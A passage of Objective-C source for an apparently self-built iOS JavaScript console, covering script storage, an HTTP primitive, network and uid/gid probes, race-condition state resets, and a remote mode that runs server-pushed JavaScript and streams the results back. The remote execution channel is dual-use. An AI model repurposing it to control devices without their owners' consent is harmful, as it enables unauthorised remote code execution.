    return out;
}
// docs 优先（用户覆盖），否则 bundle
static NSString *loadScriptByName(NSString *name) {
    NSString *dp = [docsDir() stringByAppendingPathComponent:name];
    if ([[NSFileManager defaultManager] fileExistsAtPath:dp])
        return [NSString stringWithContentsOfFile:dp encoding:NSUTF8StringEncoding error:nil];
    return loadBundledScript(name);
}
static NSString *saveScriptToDocs(NSString *name, NSString *code) {
    if (name.length == 0) return @"[saveScript] empty name";
    if (![name hasSuffix:@".js"]) name = [name stringByAppendingString:@".js"];
    NSString *dp = [docsDir() stringByAppendingPathComponent:name];
    NSError *e;
    if ([code writeToFile:dp atomically:YES encoding:NSUTF8StringEncoding error:&e])
        return [NSString stringWithFormat:@"saved -> %@", name];
    return [NSString stringWithFormat:@"[saveScript error] %@", e.localizedDescription];
}
static NSString *deleteDocScript(NSString *name) {
    if (![name hasSuffix:@".js"]) name = [name stringByAppendingString:@".js"];
    NSString *dp = [docsDir() stringByAppendingPathComponent:name];
    if (![[NSFileManager defaultManager] fileExistsAtPath:dp]) return @"[deleteScript] not found";
    NSError *e;
    if ([[NSFileManager defaultManager] removeItemAtPath:dp error:&e])
        return [NSString stringWithFormat:@"deleted -> %@", name];
    return [NSString stringWithFormat:@"[deleteScript error] %@", e.localizedDescription];
}


// ============================================================
//  全局：流式输出缓冲（受保护，UI 加载逻辑锁死在此文件，修补页不可编辑）
// ============================================================
static __weak UITextView *gOutTV = nil;
static NSMutableString *gOutBuf = nil;

// ---- 桥独立开关状态（持久化 Documents/.ryc_bridge_states.json）----
static NSString *bridgeStatesPath(void) {
    return [docsDir() stringByAppendingPathComponent:@".ryc_bridge_states.json"];
}
static NSMutableDictionary *bridgeStates(void) {
    NSString *p = bridgeStatesPath();
    NSData *d = [NSData dataWithContentsOfFile:p];
    if (d) {
        id o = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
        if ([o isKindOfClass:[NSDictionary class]]) return [o mutableCopy];
    }
    return [NSMutableDictionary dictionary];
}
static BOOL bridgeIsEnabled(NSString *name) {
    NSDictionary *s = bridgeStates();
    id v = s[name];
    if (v == nil) return YES;            // 默认开启
    return [v boolValue];
}
static void setBridgeEnabled(NSString *name, BOOL on) {
    NSMutableDictionary *s = bridgeStates();
    s[name] = @(on);
    NSData *d = [NSJSONSerialization dataWithJSONObject:s options:0 error:nil];
    [d writeToFile:bridgeStatesPath() atomically:YES];
}

// ---- engine.js（可编辑执行引擎，热重载；改坏仅报错不崩 App）----
static NSString *engineDocPath(void) { return [docsDir() stringByAppendingPathComponent:@"engine.js"]; }
static NSString *loadEngineSource(void) {
    NSString *dp = engineDocPath();
    if ([[NSFileManager defaultManager] fileExistsAtPath:dp])
        return [NSString stringWithContentsOfFile:dp encoding:NSUTF8StringEncoding error:nil];
    return loadBundledScript(@"engine.js");
}

// ---- 同步 HTTP 请求（NSURLSession + 信号量；支持 https / 自定义 header / JSON body）----
// 返回 JSON 字符串：{ok, status, body, len, error}
// 注意：跑在调用线程；ATS 限制见 Info.plist（https 无限制，局域网 http 需 NSAllowsLocalNetworking）
static NSString *httpRequestNative(NSDictionary *opts) {
    if (![opts isKindOfClass:[NSDictionary class]]) {
        return @"{\"ok\":false,\"error\":\"opts must be an object\"}";
    }
    NSString *urlStr = opts[@"url"];
    if (![urlStr isKindOfClass:[NSString class]] || urlStr.length == 0) {
        return @"{\"ok\":false,\"error\":\"missing url\"}";
    }
    NSURL *url = [NSURL URLWithString:urlStr];
    if (url == nil) {
        return @"{\"ok\":false,\"error\":\"bad url\"}";
    }

    NSString *method = [opts[@"method"] isKindOfClass:[NSString class]]
        ? [(NSString *)opts[@"method"] uppercaseString] : @"GET";
    NSDictionary *headers = [opts[@"headers"] isKindOfClass:[NSDictionary class]] ? opts[@"headers"] : nil;
    NSNumber *timeoutN = [opts[@"timeout"] isKindOfClass:[NSNumber class]] ? opts[@"timeout"] : nil;
    double timeout = timeoutN ? [timeoutN doubleValue] : 30.0;
    if (timeout <= 0) timeout = 30.0;

    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = method;
    req.timeoutInterval = timeout;
    for (NSString *k in headers) {
        id v = headers[k];
        if ([k isKindOfClass:[NSString class]] && v != nil) {
            [req setValue:[v description] forHTTPHeaderField:k];
        }
    }

    id body = opts[@"body"];
    if ([body isKindOfClass:[NSString class]]) {
        req.HTTPBody = [(NSString *)body dataUsingEncoding:NSUTF8StringEncoding];
        if (headers[@"Content-Type"] == nil && headers[@"content-type"] == nil) {
            [req setValue:@"application/json; charset=utf-8" forHTTPHeaderField:@"Content-Type"];
        }
    } else if ([body isKindOfClass:[NSData class]]) {
        req.HTTPBody = (NSData *)body;
    }

    __block NSData *respData = nil;
    __block NSHTTPURLResponse *resp = nil;
    __block NSError *nerr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);

    NSURLSessionConfiguration *cfg = [NSURLSessionConfiguration ephemeralSessionConfiguration];
    cfg.timeoutIntervalForRequest = timeout;
    NSURLSession *sess = [NSURLSession sessionWithConfiguration:cfg];
    NSURLSessionDataTask *task = [sess dataTaskWithRequest:req
                                        completionHandler:^(NSData *d, NSURLResponse *r, NSError *e) {
        respData = d;
        if ([r isKindOfClass:[NSHTTPURLResponse class]]) resp = (NSHTTPURLResponse *)r;
        nerr = e;
        dispatch_semaphore_signal(sem);
    }];
    [task resume];

    long long waitNs = (long long)((timeout + 5.0) * NSEC_PER_SEC);
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, waitNs)) != 0) {
        [task cancel];
        [sess invalidateAndCancel];
        return @"{\"ok\":false,\"status\":0,\"body\":\"\",\"len\":0,\"error\":\"timeout\"}";
    }
    [sess finishTasksAndInvalidate];

    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    if (nerr) {
        out[@"ok"] = @NO;
        out[@"error"] = [nerr localizedDescription] ?: @"request failed";
    } else {
        out[@"ok"] = @YES;
    }
    out[@"status"] = @(resp ? resp.statusCode : 0);
    NSString *text = respData ? [[NSString alloc] initWithData:respData encoding:NSUTF8StringEncoding] : nil;
    out[@"body"] = text ? text : @"";
    out[@"len"] = @(respData ? (long)respData.length : 0);

    NSData *jd = [NSJSONSerialization dataWithJSONObject:out options:0 error:NULL];
    NSString *s = jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : nil;
    return s ? s : @"{\"ok\":false,\"error\":\"serialize failed\"}";
}

// ---- 安装原生原语（从 #4 原 runCode 提取，行为完全一致）----
// ============================================================
//  V2.4.13 环境状态 / 重置 / 网络可达性（「权限与安全 → 环境」页 + env* 原语）
//  —— 这些函数引用本文件顶部的环境质量全局（gSharedMap / gBatches / gRaceSlots / gRaceStop）。
// ============================================================

// 接口归类：Wi-Fi / 个人热点 / 蜂窝移动数据 / 其它
static NSString *RYIfKind(NSString *n) {
    if ([n hasPrefix:@"en"])      return @"wifi";      // en0/en1：Wi-Fi（有线以太网同理）
    if ([n hasPrefix:@"bridge"])  return @"hotspot";   // bridge100：个人热点（服务于连上热点的电脑）
    if ([n hasPrefix:@"pdp_ip"] || [n hasPrefix:@"ipsec"]) return @"cellular"; // 蜂窝数据
    if ([n hasPrefix:@"awdl"])    return @"awdl";      // Apple Wireless Direct Link（隔空投送等，不算上网通道）
    if ([n hasPrefix:@"lo"])      return @"loopback";
    if ([n hasPrefix:@"utun"])    return @"vpn";
    return @"other";
}

// 枚举所有网络接口 IP（IPv4/IPv6），顺带给出 kind 归类
NSString *RYInterfaceIPsJSON(void) {
    struct ifaddrs *addrs = NULL;
    if (getifaddrs(&addrs) != 0 || addrs == NULL) return @"[]";
    NSMutableArray *list = [NSMutableArray array];
    for (struct ifaddrs *p = addrs; p != NULL; p = p->ifa_next) {
        if (p->ifa_addr == NULL) continue;
        int fam = p->ifa_addr->sa_family;
        if (fam != AF_INET && fam != AF_INET6) continue;
        NSString *name = [NSString stringWithUTF8String:p->ifa_name ? p->ifa_name : ""];
        char buf[INET6_ADDRSTRLEN] = {0};
        const void *addr = (fam == AF_INET)
            ? (const void *)&((struct sockaddr_in *)p->ifa_addr)->sin_addr
            : (const void *)&((struct sockaddr_in6 *)p->ifa_addr)->sin6_addr;
        if (inet_ntop(fam, addr, buf, sizeof(buf)) == NULL) continue;
        [list addObject:@{@"if": name,
                          @"family": fam == AF_INET ? @"inet" : @"inet6",
                          @"kind": RYIfKind(name),
                          @"ip": [NSString stringWithUTF8String:buf]}];
    }
    freeifaddrs(addrs);
    NSData *jd = [NSJSONSerialization dataWithJSONObject:list options:0 error:NULL];
    return jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : @"[]";
}

// ★ 分类端点（V2.4.14）：Wi-Fi / 个人热点 / 蜂窝，各自只取 IPv4。
//   「没有的那一类就不出现」——没连 Wi-Fi 就没有 wifi 键，没开蜂窝就没有 cellular 键。
//   hasAny=false = 网都没有 → 服务端无法给出可达地址，启动监听应直接报错。
NSString *RYNetworkEndpointsJSON(void) {
    struct ifaddrs *addrs = NULL;
    NSMutableDictionary *d = [NSMutableDictionary dictionary];
    NSMutableArray *all = [NSMutableArray array];
    if (getifaddrs(&addrs) == 0 && addrs) {
        for (struct ifaddrs *p = addrs; p != NULL; p = p->ifa_next) {
            if (p->ifa_addr == NULL || p->ifa_addr->sa_family != AF_INET) continue;
            char buf[INET_ADDRSTRLEN] = {0};
            if (inet_ntop(AF_INET, &((struct sockaddr_in *)p->ifa_addr)->sin_addr, buf, sizeof(buf)) == NULL) continue;
            NSString *ip = [NSString stringWithUTF8String:buf];
            if ([ip hasPrefix:@"127."]) continue;
            NSString *name = [NSString stringWithUTF8String:p->ifa_name ? p->ifa_name : ""];
            NSString *kind = RYIfKind(name);
            if ([kind isEqualToString:@"awdl"] || [kind isEqualToString:@"loopback"]) continue;
            NSDictionary *e = @{@"if": name, @"kind": kind, @"ip": ip};
            [all addObject:e];
            if (!d[kind]) d[kind] = e;      // 同类取第一个（en0 优先于 en1）
        }
        freeifaddrs(addrs);
    }
    d[@"hasAny"] = @(all.count > 0);
    d[@"all"] = all;
    NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    return jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : @"{\"hasAny\":false}";
}

// 「最可能对电脑可达」的那个 IP：Wi-Fi 优先 → 个人热点 → 蜂窝 → 其它非回环接口。
// ★ 排序修过（V2.4.14）：早期把 bridge100(热点) 排第一，用户在 Wi-Fi 下会拿到 172.20.10.1，
//   而电脑在同网段 Wi-Fi 上根本连不到这个地址。现在 Wi-Fi 优先，热点只在没有 Wi-Fi 时才被选中。
NSString *RYReachableIP(void) {
    struct ifaddrs *addrs = NULL;
    if (getifaddrs(&addrs) != 0 || addrs == NULL) return @"?";
    NSArray *pri = @[@"en0", @"en1", @"bridge100", @"pdp_ip0", @"ipsec0"];
    NSString *found = nil, *fallback = nil;
    // ★ 必须**按 pri 顺序逐个接口名查找**，不能一遍扫过去看"谁在 pri 里"——
    //   getifaddrs 的枚举顺序不保证，旧实现实际是"枚举里先出现哪个就用哪个"，
    //   于是 bridge100 排在 en0 前面时就会选中热点，pri 数组写了等于没写（V2.4.16 修正）。
    for (NSString *want in pri) {
        for (struct ifaddrs *p = addrs; p != NULL; p = p->ifa_next) {
            if (p->ifa_addr == NULL || p->ifa_addr->sa_family != AF_INET) continue;
            NSString *name = [NSString stringWithUTF8String:p->ifa_name ? p->ifa_name : ""];
            if (![name isEqualToString:want]) continue;
            char buf[INET_ADDRSTRLEN] = {0};
            if (inet_ntop(AF_INET, &((struct sockaddr_in *)p->ifa_addr)->sin_addr, buf, sizeof(buf)) == NULL) continue;
            NSString *ip = [NSString stringWithUTF8String:buf];
            if ([ip hasPrefix:@"127."]) continue;
            found = ip;
            break;
        }
        if (found) break;
    }
    if (!found) {
        for (struct ifaddrs *p = addrs; p != NULL; p = p->ifa_next) {
            if (p->ifa_addr == NULL || p->ifa_addr->sa_family != AF_INET) continue;
            NSString *name = [NSString stringWithUTF8String:p->ifa_name ? p->ifa_name : ""];
            NSString *kind = RYIfKind(name);
            if ([kind isEqualToString:@"awdl"] || [kind isEqualToString:@"loopback"]) continue;
            char buf[INET_ADDRSTRLEN] = {0};
            if (inet_ntop(AF_INET, &((struct sockaddr_in *)p->ifa_addr)->sin_addr, buf, sizeof(buf)) == NULL) continue;
            NSString *ip = [NSString stringWithUTF8String:buf];
            if ([ip hasPrefix:@"127."]) continue;
            if (!fallback) fallback = ip;
        }
    }
    freeifaddrs(addrs);
    return found ?: (fallback ?: @"?");
}

// 环境状态快照：身份 + 干净与否（干净 = 无环境污染状态残留）
NSString *RYEnvironmentStateJSON(void) {
    NSInteger sharedCount = gSharedMap ? (NSInteger)gSharedMap.count : 0;
    NSInteger batchUsed = 0, batchActive = 0, slotNonZero = 0;
    for (int i = 0; i < RY_RACE_MAXBATCH; i++) {
        if (gBatches[i].used) {
            batchUsed++;
            int n = gBatches[i].n, done = 0;
            for (int w = 0; w < n && w < RY_RACE_MAXW; w++) done += atomic_load(&gBatches[i].done[w]) ? 1 : 0;
            if (done < n) batchActive++;
        }
    }
    for (int i = 0; i < 16; i++) if (atomic_load(&gRaceSlots[i]) != 0) slotNonZero++;
    NSString *srvStatus = RYAutorunStatus();
    BOOL serverRunning = (srvStatus && [srvStatus rangeOfString:@"\"running\":true"].location != NSNotFound);
    // ★ V2.4.15：clean 只看"残留"，不看服务端（服务端开着是正常工作态）
    BOOL clean = (sharedCount == 0 && batchUsed == 0 && slotNonZero == 0);
    uid_t uid = getuid(), euid = geteuid();
    gid_t gid = getgid(), egid = getegid();
    pid_t pid = getpid();
    gid_t groups[16]; int ng = getgroups(16, groups);
    if (ng < 0) ng = 0;
    NSMutableArray *garr = [NSMutableArray array];
    for (int gi = 0; gi < ng; gi++) [garr addObject:@(groups[gi])];

    NSString *ips = RYInterfaceIPsJSON();
    id ifs = [NSJSONSerialization JSONObjectWithData:[ips dataUsingEncoding:NSUTF8StringEncoding]
                                             options:0 error:NULL];
    NSMutableArray *reasons = [NSMutableArray array];
    if (sharedCount)      [reasons addObject:[NSString stringWithFormat:@"共享字典有 %ld 项", (long)sharedCount]];
    if (batchUsed)       [reasons addObject:[NSString stringWithFormat:@"%ld 个竞态批次在用", (long)batchUsed]];
    if (slotNonZero)     [reasons addObject:[NSString stringWithFormat:@"%ld 个原子槽非零", (long)slotNonZero]];
    // ★ V2.4.15：服务端运行中**不算污染**（它是工作台，不是残留）—— 旧实现把它算进 clean，
    //   导致"只要开着监听就永远显示环境不干净"，还会诱导用户去重置、进而（旧版）把监听停掉。

    NSMutableDictionary *d = [NSMutableDictionary dictionary];
    d[@"clean"]          = @(clean);
    d[@"uid"] = @(uid); d[@"euid"] = @(euid);
    d[@"gid"] = @(gid); d[@"egid"] = @(egid);
    d[@"pid"] = @(pid); d[@"groupCount"] = @(ng); d[@"groups"] = garr;
    d[@"sharedMapCount"] = @(sharedCount);
    d[@"batchUsed"]     = @(batchUsed);
    d[@"batchActive"]   = @(batchActive);
    d[@"slotNonZero"]   = @(slotNonZero);
    d[@"serverRunning"] = @(serverRunning);
    d[@"ip"]            = RYReachableIP();
    d[@"interfaces"]    = (ifs && [ifs isKindOfClass:[NSArray class]]) ? ifs : @[];
    NSString *nej = RYNetworkEndpointsJSON();
    id ne = [NSJSONSerialization JSONObjectWithData:[nej dataUsingEncoding:NSUTF8StringEncoding]
                                            options:0 error:NULL];
    d[@"net"]           = ([ne isKindOfClass:[NSDictionary class]]) ? ne : @{};
    d[@"hasNetwork"]    = @([d[@"net"][@"hasAny"] boolValue]);
    d[@"reasons"]       = reasons;
    NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    return jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : @"{\"clean\":false}";
}

// ---- V2.4.18 新增：凭据原语 envCred —— 专供 AI/脚本快速检查当前身份 ----
//   返回 uid/euid/gid/egid/groupCount/groups（原始数值全部保留，如 501 等平台常量不丢）
NSString *RYCredJSON(void) {
    uid_t uid = getuid(), euid = geteuid();
    gid_t gid = getgid(), egid = getegid();
    gid_t groups[16]; int ng = getgroups(16, groups);
    if (ng < 0) ng = 0;
    NSMutableArray *garr = [NSMutableArray array];
    for (int gi = 0; gi < ng; gi++) [garr addObject:@(groups[gi])];
    // 人话提示：iOS 越狱/自签 AppStore 外 App 通常跑在 mobile(501)；其它 UID 原样回显数值
    NSString *login = (uid == 501) ? @"mobile" : [NSString stringWithFormat:@"uid_%d", (int)uid];
    NSMutableDictionary *d = [NSMutableDictionary dictionary];
    d[@"uid"] = @(uid);
    d[@"euid"] = @(euid);
    d[@"gid"] = @(gid);
    d[@"egid"] = @(egid);
    d[@"groupCount"] = @(ng);
    d[@"groups"] = garr;
    d[@"login"] = login;
    NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    return jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : @"{}";
}

// 重置环境：清共享字典、归零原子槽、回收竞态批次 —— 避免重启 RyConsole。
// ★ V2.4.15 设计修正：**默认不停服务端**（stopServer=NO）。
//   监听进程是「工作台」：电脑端连着它干活；旧实现无条件 RYAutorunStop() 会一并掐断连接，
//   等于每次重置都要重连、Autorun 面板要重新点启动 —— 与「半自动」的初衷相悖。
//   真要停，显式传 YES（UI 的网络段开关、脚本 envReset(true) 都能停）。
NSString *RYResetEnvironment(BOOL stopServer) {
    if (gSharedMap) [gSharedMap removeAllObjects];
    else gSharedMap = [NSMutableDictionary dictionary];
    for (int i = 0; i < 16; i++) atomic_store(&gRaceSlots[i], 0);
    atomic_store(&gRaceStop, 0);
    int recycled = 0;
    for (int i = 0; i < RY_RACE_MAXBATCH; i++) {
        if (gBatches[i].used) {
            gBatches[i].used = 0; gBatches[i].joined = 0; gBatches[i].id = 0; gBatches[i].n = 0;
            if (gBatches[i].gateInited) {
                pthread_mutex_destroy(&gBatches[i].gateLock);
                pthread_cond_destroy(&gBatches[i].gateCond);
                gBatches[i].gateInited = 0;
            }
            for (int w = 0; w < RY_RACE_MAXW; w++) {
                atomic_store(&gBatches[i].done[w], 0);
                atomic_store(&gBatches[i].guarded[w], 0);
                atomic_store(&gBatches[i].taken[w], 0);
                gBatches[i].results[w] = nil;
            }
            recycled++;
        }
    }
    // 服务端：**默认保留**（只在显式要求时才停）
    NSString *srv = @"";
    id st = [NSJSONSerialization JSONObjectWithData:[(RYAutorunStatus() ?: @"") dataUsingEncoding:NSUTF8StringEncoding]
                                            options:0 error:NULL];
    BOOL wasRunning = [st isKindOfClass:[NSDictionary class]] && [st[@"running"] boolValue];
    if (stopServer) srv = RYAutorunStop() ?: @"";

    NSMutableDictionary *d = [NSMutableDictionary dictionary];
    d[@"ok"] = @YES;
    d[@"recycledBatches"] = @(recycled);
    d[@"sharedMapCleared"] = @YES;
    d[@"slotsZeroed"] = @(16);
    d[@"serverStopped"]     = @(stopServer ? YES : NO);   // 本次是否真停了
    d[@"serverKeptRunning"] = @(stopServer ? NO : YES);   // 是否保留了监听
    d[@"serverWasRunning"]  = @(wasRunning);
    d[@"serverStop"] = srv;
    if (!stopServer && wasRunning)
        d[@"note"] = @"监听已保留（重置环境不再停服务端；要停请用网络段的开关或 envReset(true)）";
    NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    return jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : @"{\"ok\":true}";
}

#pragma mark - 远程连接（Remote Device Mode · V2.4.24）
// iPad 主动出站连 RyConsoleServer（<base>/ws/device），收 push_js 在专用 JSContext 执行、流式回传。
// 设计要点：
//  - JSContext 非线程安全 → 专用串行队列 g_rmtQueue 跑所有 eval；WS 回调统一派发过去
//  - ctx 生命周期与连接绑定，断开即销毁
//  - print()/console.* 转为 {"type":"log"} 流式回传；每个 push_js 回 {"type":"result"}
//  - 免真后台保活：App 退后台连接会断（iOS 限制），前台使用场景不受影响
static NSURLSession *g_rmtSession = nil;
static NSURLSessionWebSocketTask *g_rmtTask = nil;
static JSContext *g_rmtCtx = nil;
static dispatch_queue_t g_rmtQueue = nil;
static NSString *g_rmtCurId = nil;   // 正在执行的 push_js id（异常回传要用）
static NSString *g_rmtState = @"idle";
static NSString *g_rmtLastError = nil;  // 最近一次断开原因（build57 回传 UI）
static NSString *g_rmtLastCode = nil;   // build61：最近一次 PC 推来的代码（远程页「收到的代码」区显示）
// build66：本机日志环形缓冲 —— 探针收到 / print 输出 / 结果回传事件，供远程页「连接日志」面板轮询 drain。
//   此前这些事件只 rmtDeliver 回 PC，本地面板永远看不到（用户 2026-09-29 报的）。
static NSMutableArray *g_rmtLogLines = nil;
static NSString *rmtLogTrunc(NSString *s, NSUInteger max) {   // 安全截断（不劈开代理对 / 组合字符）
    if (s.length <= max) return s;
    NSRange r = [s rangeOfComposedCharacterSequenceAtIndex:max - 1];
    return [[s substringToIndex:NSMaxRange(r)] stringByAppendingString:@"…"];
}
static void rmtLogAdd(NSString *line) {
    if (!g_rmtLogLines) g_rmtLogLines = [NSMutableArray array];
    @synchronized (g_rmtLogLines) {
        if ([g_rmtLogLines count] >= 400) [g_rmtLogLines removeObjectAtIndex:0];   // 环形：防刷屏撑爆内存
        [g_rmtLogLines addObject:line];
    }
}
static NSTimer *g_rmtPingTimer = nil;   // build61：WS 模式保活定时器（sendPing 心跳）
// build61：保活函数前向声明（须在 rmtTeardown / rmtHandleMessage 调用前可见）
static void rmtStartPing(void);
static void rmtStopPing(void);
// build62：远程连接实时活动（灵动岛）驱动 —— 模仿监听保活：连接即点亮、心跳续保鲜、断开即熄
static void rmtStartLATimer(void);
static void rmtStopLATimer(void);
static NSString *rmtServerHost(void);
static NSString *g_rmtToken = nil;      // didOpen 后才发 auth（build58：握手完成前不发不收）
static NSInteger g_rmtGen = 0;          // 会话代际：stop/teardown 时自增，作废悬空重试与旧回调
static NSInteger g_rmtAttempt = 0;      // 当前会话内的连接尝试次数
static const NSInteger g_rmtAttemptMax = 3;  // 握手失败最多重试次数（iPadOS beta didOpen 误触）
static NSString *g_rmtURL = nil;        // 重试用的归一化地址（ws://.../ws/device）
static NSString *g_rmtMode = @"ws";     // 通道模式："ws" | "lp"（长轮询降级，build60）
static NSString *g_rmtLPBase = nil;     // 长轮询用 base（https://host[:port][/path]）
static NSString *g_rmtDID = nil;        // 长轮询会话 id（服务端 register 下发）
static NSString *g_rmtLPToken = nil;    // 长轮询会话令牌
static NSURLSession *g_rmtLPSession = nil;
static NSInteger g_rmtLPFails = 0;      // 长轮询连续失败计数
static NSInteger g_rmtCodeCount = 0;    // build62：远程实时活动「收到代码段数」指标
static NSTimer *g_rmtLATimer = nil;     // build62：远程实时活动保鲜定时器（每 60s touch 一次）

static NSString *rmtNormalizeURL(NSString *in) {
    NSString *u = [in stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (u.length == 0) return nil;
    if (![u hasPrefix:@"http://"] && ![u hasPrefix:@"https://"]) u = [@"https://" stringByAppendingString:u];
    NSURL *pu = [NSURL URLWithString:u];
    if (!pu || !pu.host) return nil;
    NSString *scheme = [pu.scheme.lowercaseString isEqualToString:@"https"] ? @"wss" : @"ws";
    NSString *auth = [NSString stringWithFormat:@"%@://%@", scheme, pu.host];
    if (pu.port) auth = [auth stringByAppendingFormat:@":%@", [pu.port stringValue]];
    NSString *path = (pu.path.length > 1) ? pu.path : @"";
    while ([path hasSuffix:@"/"]) path = [path substringToIndex:path.length - 1];
    return [auth stringByAppendingString:[path stringByAppendingString:@"/ws/device"]];
}

// 长轮询用的 base（不带 /ws/device 后缀）
static NSString *rmtNormalizeBase(NSString *in) {
    NSString *u = [in stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (u.length == 0) return nil;
    if (![u hasPrefix:@"http://"] && ![u hasPrefix:@"https://"]) u = [@"https://" stringByAppendingString:u];
    NSURL *pu = [NSURL URLWithString:u];
    if (!pu || !pu.host) return nil;
    NSMutableString *b = [NSMutableString stringWithFormat:@"%@://%@", pu.scheme.lowercaseString, pu.host];
    if (pu.port) [b appendFormat:@":%@", [pu.port stringValue]];
    NSString *path = (pu.path.length > 1) ? pu.path : @"";
    while ([path hasSuffix:@"/"]) path = [path substringToIndex:path.length - 1];
    [b appendString:path];
    return b;
}

static void rmtSend(NSDictionary *dict) {
    NSURLSessionWebSocketTask *t = g_rmtTask;
    if (!t) return;
    NSData *jd = [NSJSONSerialization dataWithJSONObject:dict options:0 error:NULL];
    if (!jd) return;
    [t sendMessage:[[NSURLSessionWebSocketMessage alloc] initWithData:jd]
                 completionHandler:^(NSError *err) { if (err) NSLog(@"[remote] send err: %@", err); }];
}

// 双模式回传路由：WS 模式走 WebSocket 帧，LP 模式走普通 HTTPS POST
static void rmtLPSend(NSDictionary *dict);   // 前置声明：rmtDeliver 定义早于后文
static void rmtDeliver(NSDictionary *dict) {
    if ([g_rmtMode isEqualToString:@"lp"]) rmtLPSend(dict);
    else rmtSend(dict);
}

static void rmtTeardown(NSString *reason) {
    g_rmtGen++;   // 作废本会话悬空的重试/旧回调
    if (g_rmtTask) { [g_rmtTask cancelWithCloseCode:NSURLSessionWebSocketCloseCodeGoingAway reason:nil]; g_rmtTask = nil; }
    if (g_rmtLPSession) { [g_rmtLPSession invalidateAndCancel]; g_rmtLPSession = nil; }
    g_rmtDID = nil; g_rmtLPToken = nil;
    g_rmtMode = @"ws";
    g_rmtCtx = nil;
    rmtStopPing();   // build61：停保活定时器
    rmtStopLATimer();                 // build62：停实时活动保鲜定时器
    ryRemoteLiveActivityStop();       // build62：灵动岛同时熄掉
    [[RYKeepAlive shared] end];       // build63：镜像监听保活 —— 断开即释放后台静音音频 + 后台任务
    g_rmtCodeCount = 0;
    g_rmtState = @"idle";
    if (reason.length) g_rmtLastError = [reason copy];   // 断开原因回传给 UI（build57）
    NSLog(@"[remote] teardown: %@", reason);
}

// build61：WS 模式保活 —— 每 20s 发一次 ping，NAT/防火墙层面保温，防空闲被回收。
// （LP 模式天然靠 in-flight 的 poll 保温，无需额外心跳。）
static void rmtStopPing(void) {
    if (g_rmtPingTimer) { [g_rmtPingTimer invalidate]; g_rmtPingTimer = nil; }
}
static void rmtStartPing(void) {
    if (!g_rmtTask) return;
    rmtStopPing();
    g_rmtPingTimer = [NSTimer timerWithTimeInterval:20.0 repeats:YES block:^(NSTimer *t) {
        if (g_rmtTask && [g_rmtState isEqualToString:@"connected"]) {
            [g_rmtTask sendPingWithPongReceiveHandler:^(NSError *err) {
                if (err) NSLog(@"[remote] ping/pong error: %@", err);
            }];
        }
    }];
    [[NSRunLoop mainRunLoop] addTimer:g_rmtPingTimer forMode:NSRunLoopCommonModes];
}

// build62：远程连接实时活动（灵动岛）保鲜定时器 —— 模仿监听保活脉冲：
// 每 60s 调一次 ryRemoteLiveActivityTouch() 续保鲜期（数字不动），保证"还在连接"期间活动绝不 stale。
// WS / LP 两种模式通用（WS 另有 20s sendPing 保温，但那不碰实时活动）。
static void rmtStopLATimer(void) {
    if (g_rmtLATimer) { [g_rmtLATimer invalidate]; g_rmtLATimer = nil; }
}
static void rmtStartLATimer(void) {
    rmtStopLATimer();
    g_rmtLATimer = [NSTimer timerWithTimeInterval:60.0 repeats:YES block:^(NSTimer *t) {
        if (![g_rmtState isEqualToString:@"idle"]) ryRemoteLiveActivityTouch();
    }];
    [[NSRunLoop mainRunLoop] addTimer:g_rmtLATimer forMode:NSRunLoopCommonModes];
}

// build62：取当前连接的服务端主机（隧道地址或 LP base 的 host），给实时活动标题/展开态展示
static NSString *rmtServerHost(void) {
    NSString *u = [g_rmtMode isEqualToString:@"lp"] ? g_rmtLPBase : g_rmtURL;
    if (!u.length) return @"";
    NSURL *pu = [NSURL URLWithString:u];
    return pu.host ?: @"";
}

static NSString *rmtStop(void) {
    BOOL was = ![g_rmtState isEqualToString:@"idle"];
    rmtTeardown(@"user stop");
    return [NSString stringWithFormat:@"{\"ok\":true,\"wasConnected\":%@}", was ? @"true" : @"false"];
}

// V2.4.34：统一切换通道模式，并同步到灵动岛标签。
// WS 自动降级长轮询后调用，灵动岛标签才会从"WS"纠成"LP"，不再误导。
static void rmtSetMode(NSString *m) {
    if (!m || [m isEqualToString:g_rmtMode]) return;
    g_rmtMode = [m copy];
    dispatch_async(dispatch_get_main_queue(), ^{
        ryRemoteLiveActivitySetMode(g_rmtMode.UTF8String);
    });
}

static void rmtFailWhileConnecting(NSString *reason, NSInteger gen);
static void rmtConnectOnce(NSInteger gen);
static void rmtReceive(void);
static void rmtDeliver(NSDictionary *dict);   // 双模式回传：ws→rmtSend / lp→rmtLPSend
static void rmtLPSend(NSDictionary *dict);
static void rmtLPStart(NSInteger gen);        // WS 重试耗尽后的长轮询降级入口
static void rmtMakeContext(void);
static void rmtExecuteJS(NSString *pid, NSString *code);
static void rmtHandleMessage(NSDictionary *m);
static void rmtLPPoll(NSInteger gen);
static void rmtSetMode(NSString *m);          // V2.4.34：切通道模式并同步灵动岛标签
// 统一消息处理：WS 收包与 LP poll 共用（welcome/push_js）
static void rmtHandleMessage(NSDictionary *m) {
    if (![m isKindOfClass:[NSDictionary class]]) return;
    NSString *mt = m[@"type"];
    if ([mt isEqualToString:@"welcome"]) {
        // ★ 真·连上：必须收到服务端 welcome，而非依赖 didOpen（build59 修正 beta 误触）
        g_rmtState = @"connected";
        g_rmtLastError = @"";
        if ([g_rmtMode isEqualToString:@"ws"]) rmtStartPing();   // build61：WS 模式启动保活心跳
        // build64：保活 + 实时活动已在 rmtStart（用户点连接的前台入口）拉起，这里只收连接状态，
